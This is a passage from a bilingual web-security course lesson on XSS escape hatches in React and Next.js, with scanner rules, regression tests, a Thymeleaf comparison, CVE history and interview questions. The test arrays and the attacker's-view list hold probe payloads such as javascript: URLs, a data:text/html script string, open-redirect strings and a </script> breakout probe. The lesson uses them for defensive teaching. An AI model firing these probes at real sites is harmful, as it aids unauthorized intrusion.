  { id: 'JSX_SPREAD_PROPS',     severity: 'MEDIUM', pattern: /&lt;[a-z][a-z0-9]*&#92;b[^&gt;]*&#92;{&#92;.&#92;.&#92;.[a-zA-Z0-9_.]+&#92;}/ },
  { id: 'SSR_RAW_JSON_SCRIPT',  severity: 'HIGH',   pattern: /JSON&#92;.stringify&#92;(/,
    contextPattern: /application&#92;/ld&#92;+json|__INITIAL_STATE__/ }
];</code></pre>

<div class="out">[HIGH] REACT_DANGEROUS_HTML at src/components/BioCard.tsx:2
  code: return &lt;div dangerouslySetInnerHTML={{ __html: bioHtml }} /&gt;;
  fix : Remove if plain JSX works, or sanitize with DOMPurify/sanitize-html (Lesson 2.3).
[HIGH] REACT_DYNAMIC_HREF at src/components/ProfileLink.tsx:2
  code: return &lt;a href={user.website} target="_blank" rel="noopener noreferrer"&gt;Website&lt;/a&gt;;
  fix : Wrap dynamic href values with safeReactHref() allowlist validator.
[HIGH] DOM_REF_INNERHTML at src/components/TooltipBox.tsx:2
  code: if (boxRef.current) boxRef.current.innerHTML = noteFromQuery;
  fix : Use textContent or React state/JSX instead of ref.current.innerHTML.
[MEDIUM] JSX_SPREAD_PROPS at src/components/RoomBadge.tsx:2
  code: return &lt;div {...apiProps}&gt;Room B301&lt;/div&gt;;
  fix : Destructure explicit allowlisted props instead of spreading untrusted objects.
[HIGH] REACT_DANGEROUS_HTML at src/app/products/[id]/page.tsx:2
  code: return &lt;script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLd }} /&gt;;
  fix : Remove if plain JSX works, or sanitize with DOMPurify/sanitize-html (Lesson 2.3).
[HIGH] SSR_RAW_JSON_SCRIPT at src/app/products/[id]/page.tsx:1
  code: const jsonLd = JSON.stringify({ "@type": "Product", name: product.name });
  fix : Escape &lt;, &gt;, &amp;, U+2028, U+2029 with safeJsonLd() before injecting into &lt;script&gt;.
Audit complete: 6 finding(s) across 6 files.</div>

<p>Look closely at the last line: <code>6 finding(s) across 6 files</code> means <strong>6 findings inside 5 vulnerable files</strong> (<code>src/app/products/[id]/page.tsx</code> triggers two rules: <code>REACT_DANGEROUS_HTML</code> and <code>SSR_RAW_JSON_SCRIPT</code>), while <code>6 files</code> is the total number of scanned files — including the clean <code>SafeProfileLink.tsx</code>.</p>

<h4>Demo 4: Lock every fix with automated regression tests</h4>
<p>Run <code>node --test chay/sec-2-2-react/04-test-hoi-quy-react-xss.mjs</code> so no future refactor can quietly re-open any of the five escape hatches:</p>

<pre><code class="language-javascript"><span class="tok-comment">// File: chay/sec-2-2-react/04-test-hoi-quy-react-xss.mjs</span>
<span class="tok-comment">// Run : node --test chay/sec-2-2-react/04-test-hoi-quy-react-xss.mjs</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import {
  el, renderToHtml, createMockDomNode, highlightToNodes,
  safeReactHref, setRefTextSafely, pickCardProps, safeJsonLd
} from './02-va-react-nextjs.mjs';

test('1. JSX text escapes angle brackets', () =&gt; {
  assert.equal(renderToHtml('&lt;mark&gt;'), '&amp;lt;mark&amp;gt;');
});

test('2. JSON cannot preserve the element symbol', () =&gt; {
  const copy = JSON.parse(JSON.stringify(el('mark', {}, 'Room')));
  assert.throws(() =&gt; renderToHtml(copy), /Invalid element/);
});

test('3. safeReactHref allows safe URLs and blocks javascript:, control chars, data:, // and /&#92;&#92;', () =&gt; {
  assert.equal(safeReactHref('https://labflow.local/rooms'), 'https://labflow.local/rooms');
  assert.equal(safeReactHref('/rooms/B301'), '/rooms/B301');
  assert.equal(safeReactHref('mailto:help@labflow.local'), 'mailto:help@labflow.local');
  for (const bad of ['javascript:alert(1)', '  JaVaScRiPt:alert(1)', 'java&#92;tscript:alert(1)',
    'java&#92;nscript:alert(1)', 'data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;', '//evil.example/phish', '/&#92;&#92;evil.example/phish']) {
    assert.equal(safeReactHref(bad), '#');
  }
});

test('4. Highlight keeps literal text around the mark', () =&gt; {
  assert.equal(renderToHtml(highlightToNodes('Room &lt;B301&gt;', 'B301')),
    'Room &amp;lt;&lt;mark&gt;B301&lt;/mark&gt;&amp;gt;');
});

test('5. A ref receives text', () =&gt; {
  const current = createMockDomNode();
  setRefTextSafely({ current }, '&lt;mark&gt;');
  assert.equal(current.toHtml(), '&lt;div&gt;&amp;lt;mark&amp;gt;&lt;/div&gt;');
});

test('6. Card props keep only approved fields', () =&gt; {
  const card = { title: 'Room B301', 'data-room': 'B301' };
  assert.deepEqual(pickCardProps({ ...card, dangerouslySetInnerHTML: {}, onClick: true }), card);
});

test('7. JSON-LD escapes markup and line separators without losing data', () =&gt; {
  const data = { name: '&lt;/script&gt;&#92;u2028&#92;u2029' };
  const text = safeJsonLd(data);
  assert.doesNotMatch(text, /[&lt;&gt;&#92;u2028&#92;u2029]/);
  assert.deepEqual(JSON.parse(text), data);
});</code></pre>

<div class="out">✔ 1. JSX text escapes angle brackets (0.414208ms)
✔ 2. JSON cannot preserve the element symbol (0.227959ms)
✔ 3. safeReactHref allows safe URLs and blocks javascript:, control chars, data:, // and /&#92; (0.464875ms)
✔ 4. Highlight keeps literal text around the mark (0.106666ms)
✔ 5. A ref receives text (0.099958ms)
✔ 6. Card props keep only approved fields (0.382791ms)
✔ 7. JSON-LD escapes markup and line separators without losing data (0.12075ms)
ℹ tests 7
ℹ suites 0
ℹ pass 7
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 55.680542</div>

<h3>In Spring Boot / Java: the exact same auto-escape vs. escape-hatch pattern</h3>
<p>If you also build backend-rendered pages or portals in <strong>Spring Boot + Thymeleaf</strong>, the mental model transfers 1-to-1! Quick Java syntax note: <code>@Controller</code> marks a Spring MVC class that returns HTML view names, <code>@GetMapping</code> binds a GET path, and <code>URI.create(str)</code> parses a URL so you can inspect its <code>getScheme()</code> safely. Just as React auto-escapes <code>{bio}</code> while <code>dangerouslySetInnerHTML</code> and <code>href</code> open holes, Thymeleaf auto-escapes <code>th:text</code> while <code>th:utext</code> (unescaped text) and unvalidated <code>th:href</code> open the exact same holes. Similarly, Thymeleaf's <code>th:inline="javascript"</code> with <code>/*[[&#36;{product}]]*/</code> safely escapes <code>&lt;/script&gt;</code>, whereas writing raw JSON into <code>&lt;script th:utext="..."&gt;</code> recreates Next.js's JSON-LD breakout bug (illustrative snippet below — not executed in this lesson; mirrors Demos 1 and 2 above):</p>

<pre><code class="language-java"><span class="tok-comment">// Illustrative Spring Boot + Thymeleaf snippet (not executed here; mirrors Demos 1 &amp; 2)</span>
@Controller
public class ProfileController {
  @GetMapping("/profile")
  public String profile(@RequestParam String bio, @RequestParam String website, Model model) {
    model.addAttribute("bio", bio);
    model.addAttribute("safeWebsite", safeHref(website));
    return "profile";
  }

  static String safeHref(String raw) {
    if (raw == null || raw.chars().anyMatch(c -&gt; c &lt; 0x20 || c == 0x7f)) return "#";
    String cleaned = raw.trim();
    if (cleaned.startsWith("/") &amp;&amp; !cleaned.startsWith("//") &amp;&amp; !cleaned.startsWith("/&#92;&#92;")) {
      return cleaned;
    }
    try {
      String scheme = URI.create(cleaned).getScheme();
      return ("http".equalsIgnoreCase(scheme) || "https".equalsIgnoreCase(scheme)
          || "mailto".equalsIgnoreCase(scheme)) ? cleaned : "#";
    } catch (IllegalArgumentException ex) {
      return "#";
    }
  }
}
<span class="tok-comment">/* In profile.html (Thymeleaf):
   SAFE  : &lt;p th:text="&#36;{bio}"&gt;&lt;/p&gt;                              (like React {bio})
   UNSAFE: &lt;p th:utext="&#36;{bio}"&gt;&lt;/p&gt;                             (like dangerouslySetInnerHTML)
   SAFE  : &lt;a th:href="&#36;{safeWebsite}" rel="noopener"&gt;Link&lt;/a&gt;   (validated URL allowlist)
   SAFE  : &lt;script th:inline="javascript"&gt;const p = /*[[&#36;{product}]]*/ {};&lt;/script&gt;
*/</span></code></pre>

<h3>The attacker's view: how React/Next.js XSS is discovered, real-world incidents, and a real student-project lesson</h3>
<p>When an attacker or penetration tester audits a React or Next.js application, they do not waste time throwing <code>&lt;script&gt;alert(1)&lt;/script&gt;</code> blindly at normal JSX text boxes. Instead, they hunt straight for the escape hatches:</p>
<ul>
  <li><strong>Bundle &amp; source search:</strong> opening DevTools Sources (or inspecting production JS chunks) and searching for <code>dangerouslySetInnerHTML</code>, <code>.innerHTML</code>, <code>insertAdjacentHTML</code>, <code>router.push</code>, and <code>window.location</code>.</li>
  <li><strong>URL sink probing:</strong> testing every link, redirect, and avatar field ("Website", "Documentation URL", <code>?next=</code>, <code>?callbackUrl=</code>) with <code>javascript:alert(1)</code>, <code>JaVaScRiPt:alert(1)</code>, <code>java&#92;tscript:alert(1)</code>, <code>data:text/html,...</code>, <code>//evil.example</code>, and <code>/&#92;evil.example</code>.</li>
  <li><strong>SSR HTML &amp; JSON-LD inspection:</strong> submitting a harmless probe containing <code>&lt;/script&gt;</code> in a product title, course name, or profile bio and checking <em>View Page Source</em> to see whether any inline <code>&lt;script type="application/ld+json"&gt;</code> broke out prematurely.</li>
  <li><strong>Automated tooling:</strong> ESLint (<code>eslint-plugin-react</code>'s <code>react/no-danger</code> and core <code>no-script-url</code>), Semgrep React/Next.js security rules, CodeQL data-flow tracking from user inputs to DOM sinks, and dynamic scanning with OWASP ZAP (covered hands-on in <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>).</li>
</ul>

<p><strong>Three real-world verified security milestones in React &amp; Next.js:</strong></p>
<ul>
  <li><strong>React 0.14 <code>$$typeof</code> defence (2015):</strong> Early React elements were plain objects without a <code>Symbol</code> marker. Security researchers showed that if an application accidentally passed an attacker-controlled JSON object from an API or database as a React child, the attacker could forge a fake element object containing <code>dangerouslySetInnerHTML</code> or an <code>&lt;iframe&gt;</code>. React 0.14 introduced <code>$$typeof: Symbol.for('react.element')</code> specifically to block JSON-forged element trees (updated to <code>Symbol.for('react.transitional.element')</code> in React 19).</li>
  <li><strong>React SSR Attribute-Name Injection — <code>CVE-2018-6341</code> (August 2018, <code>react-dom</code> 16.0.0–16.4.1):</strong> During Server-Side Rendering, <code>ReactDOMServer</code> did not strictly validate HTML attribute <em>names</em> when an application spread attacker-controlled object keys (<code>{...userInput}</code>) onto a JSX tag. A malicious attribute key could break out of the tag and inject arbitrary HTML/JavaScript on the server. Patched across each 16.x branch in React <code>16.0.1</code>, <code>16.1.2</code>, <code>16.2.1</code>, <code>16.3.3</code>, and <code>16.4.2</code> (or upgrade to <code>&gt;= 16.4.2</code>) — and a permanent warning against spreading untrusted objects onto JSX elements.</li>
  <li><strong>Next.js <code>next/script</code> <code>beforeInteractive</code> XSS — <code>CVE-2026-44580</code> / <code>GHSA-gx5p-jg67-6x7h</code> (May 2026, Next.js <code>&gt;= 13.0.0, &lt; 15.5.16</code> and <code>&gt;= 16.0.0, &lt; 16.2.5</code>):</strong> When applications passed untrusted or user-controllable content into <code>beforeInteractive</code> scripts, unsafe script serialization during SSR allowed attackers to break out of the script context and run arbitrary JavaScript (patched in Next.js <code>15.5.16</code> and <code>16.2.5</code>). Lesson: never feed untrusted input into <code>&lt;script&gt;</code> tags, and keep framework versions patched (Chapter 8 covers dependency updates and Dependabot).</li>
</ul>

<div class="note-ct"><strong>Real student-project lesson (14/11/2026):</strong> Even when every React component in your Next.js frontend escapes JSX cleanly, XSS can still enter through an innocent link pointing to an uploaded file. In a real student production project, two presigned Cloudflare R2 upload paths (<code>POST /files/presign</code> and <code>presignAttachment</code>) signed whatever <code>Content-Type</code> the client claimed without running <code>assertSafeUploadType</code> — allowing active HTML, SVG, or JavaScript files to be uploaded to the shared media bucket (caught while building the Object Storage lab and reproduced on a local MinIO instance; no production exploitation was observed). Any normal React <code>&lt;a href={attachmentUrl}&gt;</code> linking to such an HTML or SVG file would execute scripts in the browser! The team fixed it by routing every presign path through <code>safePresignContentType()</code> to downgrade HTML/SVG/JS/XML to <code>application/octet-stream</code>. We cover safe file uploads in depth in <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>.</div>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1 — Three kinds of XSS</a></div><div class="lz-nsub">Foundation: Stored, Reflected, DOM XSS, Same-Origin Policy, and why <code>HttpOnly</code> alone cannot stop Session Riding.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Lesson 2.2 — XSS in React and Next.js (you are here)</div><div class="lz-nsub">Auto-escaping, <code>$$typeof</code>, and the five real escape hatches: <code>dangerouslySetInnerHTML</code>, <code>href</code>, DOM refs, prop spreading, and SSR JSON-LD.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3 — Sanitising HTML and Markdown</a></div><div class="lz-nsub">When you genuinely <em>must</em> render rich HTML or user Markdown safely with DOMPurify and <code>sanitize-html</code>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4 — Content Security Policy (CSP)</a></div><div class="lz-nsub">Second line of defence: CSP nonces, strict script allowlists, and Trusted Types in case an XSS bug still slips into production.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Related courses on this platform</div><div class="lz-nsub">Deepen your framework mastery in <a href="/courses/react">React</a>, <a href="/courses/nextjs">Next.js</a>, <a href="/courses/typescript">TypeScript</a>, and <a href="/courses/spring-boot">Spring Boot</a>.</div></div></div>
</div>

<h3>How engineering teams do this at work</h3>
<p>In a professional Next.js + Express/Spring team, preventing React XSS is built into CI, code-review gates, runtime monitoring, and incident response rather than left to developer memory:</p>
<ul>
  <li><strong>Linter gates &amp; <code>CODEOWNERS</code> in CI:</strong> Enable <code>react/no-danger: "error"</code> (from <code>eslint-plugin-react</code>) and <code>no-script-url: "error"</code>. Protect shared security helpers (<code>src/lib/security.ts</code>) with GitHub <code>CODEOWNERS</code> and configure PR automation so any diff introducing <code>dangerouslySetInnerHTML</code> or an <code>eslint-disable</code> comment automatically requires AppSec / senior reviewer sign-off.</li>
  <li><strong>One shared utility module:</strong> Export a single <code>safeHref()</code> and a single <code>safeJsonLd()</code> from <code>src/lib/security.ts</code> with unit tests covering control chars, mixed case, <code>data:</code>, <code>//</code>, <code>/&#92;</code>, and <code>&lt;/script&gt;</code>. Never copy ad-hoc regexes across components.</li>
  <li><strong>TypeScript discipline:</strong> Forbid spreading <code>Record&lt;string, any&gt;</code> or raw API responses onto JSX DOM tags; pick typed props explicitly.</li>
  <li><strong>Layered defence &amp; CSP violation monitoring:</strong> Pair clean React code with a strict <strong>Content Security Policy (CSP)</strong> header (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>) sending reports to a logging endpoint (<code>report-to</code> / <code>report-uri</code>) so blocked inline-script attempts trigger alerts in production, alongside <code>HttpOnly</code> session cookies (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Lesson 4.2</a>) and automated Semgrep/CodeQL PR scans (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>).</li>
  <li><strong>Incident response when XSS slips through:</strong> Immediately patch or disable the affected component via feature flag, <strong>revoke and rotate session cookies, refresh tokens, and CSRF tokens</strong> for potentially exposed users (since attacker script may have read tokens or executed actions during the window), audit privileged server logs for abuse, and add a regression test before closing the incident.</li>
</ul>

<table>
  <thead>
    <tr>
      <th>Scenario</th>
      <th>Right fix (Production-grade)</th>
      <th>Incomplete fix developers often think is enough</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Highlighting search keywords</td>
      <td>Split string into safe JSX text + <code>&lt;mark&gt;</code> nodes (Demo 2).</td>
      <td><code>text.replace(q, '&lt;mark&gt;...&lt;/mark&gt;')</code> + <code>dangerouslySetInnerHTML</code>.</td>
    </tr>
    <tr>
      <td>Rendering rich HTML / Markdown</td>
      <td>Sanitize before SSR <em>and</em> on client with <code>isomorphic-dompurify</code> (Node + jsdom) or <code>sanitize-html</code> (Lesson 2.3).</td>
      <td>Regex <code>.replace(/&lt;script.*?&lt;&#92;/script&gt;/gi, '')</code> or sanitizing only inside <code>useEffect</code>.</td>
    </tr>
    <tr>
      <td>User-supplied <code>&lt;a href={url}&gt;</code></td>
      <td><code>safeReactHref()</code> allowlisting <code>http:</code>, <code>https:</code>, <code>mailto:</code>, single-slash <code>/</code>.</td>
      <td><code>!url.startsWith('javascript:')</code> or assuming React 19 protects every navigation call.</td>
    </tr>
    <tr>
      <td>Next.js login <code>router.push(next)</code></td>
      <td>Verify <code>/^&#92;/(?![&#92;/&#92;&#92;])/.test(next)</code> (same-origin relative path only).</td>
      <td>Checking only <code>next.startsWith('/')</code> (bypassed by <code>//evil.example</code> and <code>/&#92;evil.example</code>).</td>
    </tr>
    <tr>
      <td>Passing API data to a JSX tag</td>
      <td>Explicitly pick typed props (<code>title={data.title}</code>).</td>
      <td>Spreading raw JSON (<code>&lt;div {...data} /&gt;</code>).</td>
    </tr>
    <tr>
      <td>Next.js JSON-LD <code>&lt;script&gt;</code></td>
      <td><code>safeJsonLd(data)</code> escaping <code>&lt;</code>, <code>&gt;</code>, <code>&amp;</code> (blocks breakout) + <code>U+2028</code>, <code>U+2029</code> (legacy parsers).</td>
      <td><code>dangerouslySetInnerHTML={{ __html: JSON.stringify(data) }}</code>.</td>
    </tr>
    <tr>
      <td>Third-party DOM widget in <code>useEffect</code></td>
      <td>Use <code>ref.current.textContent</code> or a safe React wrapper API.</td>
      <td>Assigning <code>ref.current.innerHTML = userInput</code>.</td>
    </tr>
  </tbody>
</table>

<h3>What interviewers will ask</h3>
<ol>
  <li><strong>"Does React completely prevent XSS? Name three ways XSS can still happen in a React / Next.js app."</strong><br><em>Short answer:</em> No. React only auto-escapes standard JSX text nodes and attributes. XSS still happens through (1) unvalidated <code>dangerouslySetInnerHTML</code>, (2) unvalidated dynamic URLs in <code>href</code>/<code>src</code>/<code>router.push</code>/<code>window.location</code>, (3) direct DOM manipulation via <code>ref.current.innerHTML</code>, (4) spreading untrusted objects <code>{...apiProps}</code> onto JSX tags, or (5) raw <code>JSON.stringify()</code> inside a Next.js SSR <code>&lt;script type="application/ld+json"&gt;</code> tag allowing <code>&lt;/script&gt;</code> breakout.</li>
  <li><strong>"Why does every React element object have a <code>$$typeof: Symbol.for('react.element')</code> (or <code>react.transitional.element</code>) property?"</strong><br><em>Short answer:</em> To block JSON-injected fake React elements. Because <code>JSON.parse()</code> can never create a JavaScript <code>Symbol</code>, an attacker who controls an API JSON response cannot spoof an object shaped like <code>{ type: 'div', props: { dangerouslySetInnerHTML: ... } }</code> and trick React into rendering it as a component node.</li>
  <li><strong>"React 19 already blocks <code>javascript:</code> URLs in <code>href</code>. Why do we still need a URL allowlist validator in Next.js?"</strong><br><em>Short answer:</em> React 19's built-in filter blocks <code>javascript:</code> (including mixed-case, leading-control-char, and embedded-tab variants) on JSX <code>href</code>/<code>src</code>, yet it still does <em>not</em> guard imperative navigation (<code>router.push(url)</code>, <code>window.location.href</code>, <code>window.open</code>), does not block other unsafe schemes like <code>data:</code>, does not stop Open Redirect phishing via <code>//evil.example</code> or <code>/&#92;evil.example</code>, and does not cover apps still running React 18 or earlier (e.g., Next.js 14).</li>
  <li><strong>"Why is <code>JSON.stringify(product)</code> inside <code>&lt;script type='application/ld+json'&gt;</code> vulnerable to XSS — and why does sanitizing HTML only in <code>useEffect</code> fail in Next.js?"</strong><br><em>Short answer:</em> Two SSR insights: first, the browser's HTML parser scans for <code>&lt;/script&gt;</code> <em>before</em> the JSON/JS parser runs, and <code>JSON.stringify</code> does not escape <code>&lt;</code>, so escaping <code>&lt;</code> as <code>&#92;u003c</code> is mandatory. Second, Next.js streams SSR HTML before client <code>useEffect</code> executes, so any unsanitized HTML rendered during SSR fires immediately before client-side sanitization ever runs.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
  <ol>
    <li>Run <code>node chay/sec-2-2-react/01-react-escape-va-cua-thoat.mjs</code> and <code>node chay/sec-2-2-react/02-va-react-nextjs.mjs</code>. Compare output <code>[D]</code> (<code>ref.current.innerHTML</code>) with <code>[Fix 3]</code> (<code>textContent</code>), compare <code>[F]</code> (raw <code>&lt;/script&gt;</code> breakout) with <code>[Fix 5]</code> (<code>&#92;u003c/script&#92;u003e</code>), and confirm every bypass in <code>[Fix 2]</code> collapses to <code>#</code>.</li>
    <li>Run <code>node chay/sec-2-2-react/03-quet-codebase-tim-xss.mjs</code>. In a copy of that file, fix <code>src/components/ProfileLink.tsx</code> by wrapping <code>user.website</code> inside <code>safeReactHref(user.website)</code>, then re-run and watch the total findings drop from <code>6</code> to <code>5</code> (5 remaining findings across 4 vulnerable files out of 6 total scanned files).</li>
    <li>Open <code>chay/sec-2-2-react/04-test-hoi-quy-react-xss.mjs</code> and add an <strong>8th test</strong> verifying that <code>safeReactHref</code> also blocks <code>vbscript:msgbox(1)</code>, <code>javascript&amp;#58;alert(1)</code>, and <code>//attacker.example/login</code>, and that <code>safeJsonLd</code> escapes <code>&amp;</code> into <code>&#92;u0026</code>.</li>
    <li>Run <code>node --test chay/sec-2-2-react/04-test-hoi-quy-react-xss.mjs</code> to confirm all 8 tests pass.</li>
  </ol>
  <p><strong>Done when:</strong> your modified static scanner outputs <code>Audit complete: 5 finding(s) across 6 files.</code> (5 remaining findings across 4 vulnerable files, 6 files scanned) and your regression suite outputs <code>ℹ tests 8</code>, <code>ℹ pass 8</code>, <code>ℹ fail 0</code>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">JSX auto-escaping</span><span class="v">React's default conversion of text inside <code>{...}</code> into DOM Text nodes (CSR) or HTML entities (SSR) so tags never execute.</span></div>
  <div class="kv"><span class="k">$$typeof Symbol</span><span class="v">Unforgeable JavaScript <code>Symbol</code> stamped on real React elements so JSON-parsed attacker objects cannot spoof components.</span></div>
  <div class="kv"><span class="k">dangerouslySetInnerHTML</span><span class="v">React prop accepting <code>{ __html: string }</code> that deliberately disables auto-escaping and injects raw HTML markup.</span></div>
  <div class="kv"><span class="k">URL scheme allowlist</span><span class="v">Validating parsed URL protocols strictly against an explicit permitted list (e.g., <code>http:</code>, <code>https:</code>, <code>mailto:</code>) instead of blacklisting <code>javascript:</code>.</span></div>
  <div class="kv"><span class="k">Prop spreading ({...props})</span><span class="v">Copying all keys of an object onto a JSX tag — dangerous if the object comes from untrusted input and can inject <code>dangerouslySetInnerHTML</code>.</span></div>
  <div class="kv"><span class="k">JSON-LD script breakout</span><span class="v">Injecting <code>&lt;/script&gt;&lt;script&gt;...</code> inside raw <code>JSON.stringify()</code> embedded in an SSR <code>&lt;script&gt;</code> tag because <code>&lt;</code> is not escaped.</span></div>
  <div class="kv"><span class="k">Sanitize before SSR</span><span class="v">Running HTML sanitization (e.g., via <code>isomorphic-dompurify</code> or <code>sanitize-html</code>) before server-side rendering outputs HTML, rather than sanitizing too late inside client <code>useEffect</code>.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>React auto-escapes plain JSX text and standard attributes on both client (DOM <code>Text</code> nodes) and server (HTML entities), and uses the <code>$$typeof</code> <code>Symbol</code> to reject JSON-forged React elements.</li>
  <li><code>dangerouslySetInnerHTML</code> bypasses React's protection completely — avoid it whenever structured JSX works (like search highlighting), and sanitize before SSR with <code>isomorphic-dompurify</code> or <code>sanitize-html</code> (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>) when rich HTML is truly required.</li>
  <li>Never validate <code>href</code>, <code>Link</code>, or <code>router.push</code> with a blacklist like <code>!url.startsWith('javascript:')</code>; reject ASCII control chars and allowlist only <code>http:</code>, <code>https:</code>, <code>mailto:</code>, and single-slash relative paths (<code>/^&#92;/(?![&#92;/&#92;&#92;])/</code>).</li>
  <li>Never assign untrusted strings to <code>ref.current.innerHTML</code> (use <code>textContent</code> or JSX) and never spread untrusted API objects (<code>{...apiProps}</code>) onto JSX elements — pick explicit typed props instead.</li>
  <li>In Next.js SSR JSON-LD <code>&lt;script&gt;</code> blocks, escape <code>&lt;</code>, <code>&gt;</code>, and <code>&amp;</code> so <code>&lt;/script&gt;</code> cannot break out (plus <code>U+2028</code> and <code>U+2029</code> as an extra safeguard for older JS parsers).</li>
  <li>Enforce these rules in CI with ESLint (<code>react/no-danger</code>, <code>no-script-url</code>), <code>CODEOWNERS</code>, Semgrep/CodeQL, CSP violation reports, and automated <code>node --test</code> regression tests.</li>
</ul>

<a class="link-card" href="https://react.dev/reference/react-dom/components/common" target="_blank" rel="noopener">
  <span class="lc-ico">⚛️</span>
  <span class="lc-body"><span class="lc-title">React Docs — Common Components &amp; dangerouslySetInnerHTML</span><span class="lc-sub">Official React documentation explaining how common DOM props and <code>dangerouslySetInnerHTML</code> behave in React.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Cross-Site Scripting Prevention Cheat Sheet</span><span class="lc-sub">Authoritative reference on context-aware encoding, safe sinks, URL validation, and framework escape hatches.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/cross-site-scripting" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — Cross-site scripting</span><span class="lc-sub">Free interactive browser labs covering attribute/href XSS, DOM sinks, and context breakouts.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Next lesson: 2.3 — Sanitising HTML and Markdown</span><span class="lc-sub">Learn how to safely allow rich text and user Markdown using DOMPurify and <code>sanitize-html</code> when JSX alone is not enough.</span></span>
</a>
<a class="link-card" href="/courses/nextjs">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">Related course: Next.js — The React Framework</span><span class="lc-sub">Review App Router, React Server Components, hydration, and routing patterns referenced throughout this lesson.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 2 · Bài 2.2 · Cross-site scripting (XSS)</span>
<h2>React tự thoát ký tự trong JSX — cho tới khi bạn tự mở một trong các cửa thoát hiểm</h2>
<p class="lead">Một trong những câu nói quen thuộc nhất ở đồ án sinh viên và phỏng vấn thực tập là: <em>"Dự án tụi em dùng React và Next.js nên không sợ XSS đâu."</em> Câu đó chỉ đúng một nửa — và nửa sai còn lại đủ làm toang cả trang web. Lớp dựng giao diện <strong>JSX</strong> của React đúng là tự động thoát ký tự (<strong>auto-escaping</strong> — biến ký tự đặc biệt thành chữ thường vô hại) cho mọi đoạn chữ đặt trong dấu ngoặc nhọn, chặn được phần lớn lỗi nối chuỗi HTML thô mà ta vừa thấy ở <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a> (<strong>CWE-79</strong>, thuộc nhóm <strong>A05:2025 Injection</strong>, trước là <strong>A03:2021 Injection</strong>). Nhưng React và Next.js vẫn cố tình để sẵn năm "cửa thoát hiểm" (<strong>escape hatches</strong>) — <code>dangerouslySetInnerHTML</code>, đường dẫn <code>href</code> không kiểm, tham chiếu DOM trực tiếp (<code>ref.current.innerHTML</code>), trải thuộc tính <code>{...props}</code> không kiểm soát và thẻ <code>&lt;script&gt;</code> JSON-LD khi dựng trang phía máy chủ — và chỉ cần mở nhầm một cửa, XSS quay trở lại nguyên vẹn. Trong bài này, bạn sẽ hiểu tận gốc cơ chế bảo vệ của React, tự tay bẻ gãy cả năm cửa thoát hiểm ngay trên máy, vá sạch từng chỗ, chạy công cụ quét tĩnh mã nguồn và khoá chặt bằng bộ test hồi quy.</p>

<div class="callout warn"><strong>Ranh giới đạo đức trước khi chạy thử:</strong> toàn bộ chuỗi tấn công XSS và kịch bản dựng trang trong bài này chỉ chạy cục bộ bằng Node.js ngay trên máy tính của bạn (không gửi request ra mạng ngoài). Tuyệt đối không thử payload XSS lên cổng thông tin trường, web của bạn bè hay bất kỳ hệ thống nào bạn không sở hữu và không có văn bản cho phép kiểm thử.</div>

<h3>Cơ chế tự thoát ký tự của React hoạt động ra sao — và dừng lại ở đâu</h3>
<p>Hãy tưởng tượng một quầy giao dịch ngân hàng có tấm <strong>kính chống đạn</strong> cao kịch trần. Khách hàng đẩy phiếu gửi tiền viết tay qua khe nhỏ bên dưới. Dù khách có viết vào tờ phiếu dòng chữ <em>"LỆNH KHẨN CỦA GIÁM ĐỐC: CHUYỂN HẾT TIỀN CHO TÔI"</em>, giao dịch viên vẫn chỉ xem tờ giấy đó là <strong>dữ liệu khách điền (data)</strong>, tuyệt đối không coi đó là mệnh lệnh nội bộ của giám đốc. Cú pháp biểu thức JSX <code>&lt;p&gt;{userBio}&lt;/p&gt;</code> trong React hoạt động đúng như tấm kính chống đạn ấy: mọi chuỗi nằm trong dấu ngoặc nhọn chỉ được đối xử như văn bản thuần, không bao giờ thành thẻ HTML.</p>
